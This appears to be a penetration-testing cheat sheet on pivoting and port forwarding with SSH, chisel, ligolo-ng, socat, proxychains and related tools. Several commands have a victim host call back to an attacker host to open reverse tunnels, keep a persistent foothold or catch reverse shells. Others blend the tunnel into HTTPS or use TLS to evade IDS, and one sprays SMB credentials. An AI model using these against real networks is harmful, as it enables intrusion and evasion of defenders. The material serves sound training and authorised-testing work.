---
title: Pivoting & Port Forwarding
description: >-
  SSH and SOCKS pivoting patterns with clear listener placement, remote DNS behavior, and tunnel troubleshooting.
icon: hard-drive
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Pivoting & Port Forwarding

## Pivoting & Port Forwarding — Cheat Sheet

{% hint style="info" %}
**What is Pivoting & Port Forwarding?**

Port forwarding carries traffic through a reachable intermediate host. Local forwards listen on your machine, remote forwards listen on the SSH server, and dynamic forwards provide a SOCKS proxy for multiple destinations.
{% endhint %}

<details open>

<summary>SSH Local Forward (-L)</summary>

{% code title="Local forward: traffic enters YOUR machine, exits at the SSH server." overflow="wrap" %}
```bash
ssh -L 8080:127.0.0.1:80 user@pivot
```
{% endcode %}

{% code title="The destination is resolved from the SSH server&#x27;s perspective." overflow="wrap" %}
```bash
ssh -L 3306:10.10.10.5:3306 user@pivot
```
{% endcode %}

{% code title="Default sshd only allows remote bind if GatewayPorts yes/clientspecified." overflow="wrap" %}
```bash
ssh -L 0.0.0.0:8080:10.10.10.5:80 user@pivot
```
{% endcode %}

{% code title="-N keeps the channel open without spawning a command." overflow="wrap" %}
```bash
ssh -N -f -L 445:10.10.10.5:445 user@pivot
```
{% endcode %}

{% code title="Chain multiple -L flags in one session to expose several internal services at once." overflow="wrap" %}
```bash
ssh -L 8443:internal.corp:443 -L 5985:dc01:5985 user@pivot
```
{% endcode %}

{% code title="Use the local forward: tools target 127.0.0.1:&lt;localport&gt;, traffic tunnels to the internal host." overflow="wrap" %}
```bash
smbclient -L //127.0.0.1 -p 445 -U user
```
{% endcode %}

</details>

<details open>

<summary>SSH Remote Forward (-R)</summary>

{% code title="Remote forward: the listener opens on the SSH SERVER (attacker)." overflow="wrap" %}
```bash
ssh -R 9001:127.0.0.1:9001 user@attacker
```
{% endcode %}

{% code title="Classic when outbound SSH from the victim is allowed but inbound is blocked." overflow="wrap" %}
```bash
ssh -R 8888:10.10.10.5:80 user@attacker
```
{% endcode %}

{% code title="Reverse SOCKS without any extra tooling — use with proxychains." overflow="wrap" %}
```bash
ssh -R 1080 user@attacker
```
{% endcode %}

{% code title="Edit /etc/ssh/sshd_config on the attacker, then restart sshd." overflow="wrap" %}
```bash
ssh -N -R 0.0.0.0:3389:10.10.10.5:3389 user@attacker
```
{% endcode %}

{% code title="Phone home so the attacker can SSH back into the victim via the attacker&#x27;s localhost:2222 (persistence/foothold)." overflow="wrap" %}
```bash
ssh -R 2222:127.0.0.1:22 user@attacker
```
{% endcode %}

{% code title="sshd_config directive on the listening end — required to bind -R/-D forwards on non-loopback interfaces." overflow="wrap" %}
```text
GatewayPorts yes
```
{% endcode %}

</details>

<details open>

<summary>SSH Dynamic / SOCKS (-D)</summary>

{% code title="The single most useful pivot primitive: dynamic = SOCKS." overflow="wrap" %}
```bash
ssh -D 1080 user@pivot
```
{% endcode %}

{% code title="SOCKS bound on all interfaces (no shell) for team use; combine with proxychains/Burp upstream proxy." overflow="wrap" %}
```bash
ssh -N -D 0.0.0.0:1080 user@pivot
```
{% endcode %}

{% code title="ProxyJump (-J) replaces fragile -t ssh ... ssh chains." overflow="wrap" %}
```bash
ssh -D 1080 -J jumphost user@pivot
```
{% endcode %}

{% code title="Always -sT -Pn over SOCKS; -sS and ping won&#x27;t traverse it." overflow="wrap" %}
```text
proxychains nmap -sT -Pn -n 10.10.10.0/24
```
{% endcode %}

{% code title="Spray/enumerate SMB internally through the dynamic forward." overflow="wrap" %}
```text
proxychains crackmapexec smb 10.10.10.0/24
```
{% endcode %}

{% code title="Native SOCKS support in curl — resolve DNS on the proxy side (-hostname) to avoid DNS leaks." overflow="wrap" %}
```bash
curl --socks5-hostname 127.0.0.1:1080 http://internal/
```
{% endcode %}

</details>

<details open>

<summary>chisel (Reverse SOCKS &amp; Forwards)</summary>

{% code title="Single static Go binary — drop it anywhere, no deps." overflow="wrap" %}
```bash
chisel server -p 8080 --reverse  # attacker
```
{% endcode %}

{% code title="Best when the victim has no inbound but allows outbound 8080/443." overflow="wrap" %}
```bash
chisel client 10.10.14.2:8080 R:socks  # victim
```
{% endcode %}

{% code title="Reverse single-port forward — surface an internal RDP host on the attacker&#x27;s port 3389." overflow="wrap" %}
```bash
chisel client 10.10.14.2:8080 R:3389:10.10.10.5:3389
```
{% endcode %}

{% code title="Expose a service bound to the victim&#x27;s loopback on the attacker&#x27;s port 8000." overflow="wrap" %}
```bash
chisel client 10.10.14.2:8080 R:8000:127.0.0.1:8000
```
{% endcode %}

{% code title="Run over 443 with a Let&#x27;s Encrypt cert so the tunnel blends into HTTPS egress." overflow="wrap" %}
```bash
chisel server -p 443 --reverse --tls-domain x.com
```
{% endcode %}

{% code title="Authenticated client with keepalive so idle NAT/firewall states don&#x27;t drop the tunnel." overflow="wrap" %}
```bash
chisel client --auth user:pass --keepalive 25s host:8080 R:socks
```
{% endcode %}

</details>

<details open>

<summary>ligolo-ng (TUN Interface)</summary>

{% code title="ligolo routes via a real interface — no proxychains, full TCP/UDP/ICMP." overflow="wrap" %}
```bash
sudo ip tuntap add user $USER mode tun ligolo && sudo ip link set ligolo up
```
{% endcode %}

{% code title="Start the ligolo-ng proxy/listener with a self-signed cert on the attacker." overflow="wrap" %}
```bash
./proxy -selfcert -laddr 0.0.0.0:11601  # attacker
```
{% endcode %}

{% code title="Run the agent on the victim; it dials back and registers a session in the proxy console." overflow="wrap" %}
```bash
./agent -connect 10.10.14.2:11601 -ignore-cert  # victim
```
{% endcode %}

{% code title="Run &#x27;ifconfig&#x27;/&#x27;autoroute&#x27; inside the session to enumerate reachable subnets." overflow="wrap" %}
```text
session  →  start
```
{% endcode %}

{% code title="This is why ligolo beats SOCKS: native routing, no -sT limitation." overflow="wrap" %}
```bash
sudo ip route add 10.10.10.0/24 dev ligolo
```
{% endcode %}

{% code title="Agent-side listener: forward a victim-network port back to the attacker (e.g. catch a reverse shell from deeper hosts)." overflow="wrap" %}
```text
listener_add --addr 0.0.0.0:1234 --to 127.0.0.1:4444
```
{% endcode %}

{% code title="Use ligolo&#x27;s magic 240.0.0.1 to reach services on the agent host&#x27;s own loopback (127.0.0.1)." overflow="wrap" %}
```bash
sudo ip route add 240.0.0.1/32 dev ligolo
```
{% endcode %}

</details>

<details open>

<summary>socat / netcat Relays</summary>

{% code title="fork handles concurrent connections; reuseaddr avoids TIME_WAIT bind errors." overflow="wrap" %}
```bash
socat TCP-LISTEN:8080,fork,reuseaddr TCP:10.10.10.5:80
```
{% endcode %}

{% code title="Loopback relay to redirect a reverse shell that can only reach the pivot&#x27;s localhost." overflow="wrap" %}
```bash
socat TCP-LISTEN:9001,fork TCP:127.0.0.1:9001 &
```
{% endcode %}

{% code title="Encrypt a relay leg with TLS to evade plaintext IDS inspection on the wire." overflow="wrap" %}
```bash
socat TCP-LISTEN:443,fork,reuseaddr OPENSSL:attacker:443,verify=0
```
{% endcode %}

{% code title="Bridge a non-SOCKS-aware tool onto an existing SOCKS proxy (here Tor/SSH on 9050)." overflow="wrap" %}
```bash
socat TCP-LISTEN:1080,fork SOCKS4A:127.0.0.1:%h:%p,socksport=9050
```
{% endcode %}

{% code title="Fallback for minimal environments; one connection at a time." overflow="wrap" %}
```text
mknod /tmp/f p; nc -lvp 8080 < /tmp/f | nc 10.10.10.5 80 > /tmp/f
```
{% endcode %}

{% code title="On Windows pivots, Meterpreter&#x27;s &#x27;portfwd add -l 3389 -p 3389 -r 10.10.10.5&#x27; gives a clean local forward without dropping binaries." overflow="wrap" %}
```text
rinetd / portfwd (Meterpreter)
```
{% endcode %}

</details>

<details open>

<summary>proxychains, sshuttle &amp; Helpers</summary>

{% code title="Use socks5 (not socks4) so remote DNS works." overflow="wrap" %}
```text
socks5 127.0.0.1 1080
```
{% endcode %}

{% code title="Enable in proxychains4.conf to resolve hostnames through the proxy and prevent DNS leaks revealing your targets." overflow="wrap" %}
```text
proxy_dns
```
{% endcode %}

{% code title="Set in proxychains4.conf to skip dead proxies in a multi-hop chain (vs strict_chain which fails if any is down)." overflow="wrap" %}
```text
dynamic_chain
```
{% endcode %}

{% code title="-f loads a per-hop config so you can manage stacked SOCKS proxies (double pivot) cleanly." overflow="wrap" %}
```text
proxychains4 -f ./pc-hop2.conf nmap -sT -Pn 172.16.0.0/24
```
{% endcode %}

{% code title="Needs Python on the pivot; far smoother than per-tool SOCKS wrapping." overflow="wrap" %}
```bash
sshuttle -r user@pivot 10.10.10.0/24
```
{% endcode %}

{% code title="PuTTY&#x27;s CLI for reverse forwards from Windows victims without OpenSSH installed." overflow="wrap" %}
```text
plink.exe -R 1080 -l user -pw pass attacker
```
{% endcode %}

{% code title="Remove with &#x27;netsh interface portproxy reset&#x27;." overflow="wrap" %}
```batch
netsh interface portproxy add v4tov4 listenport=3389 connectaddress=10.10.10.5 connectport=3389
```
{% endcode %}

</details>
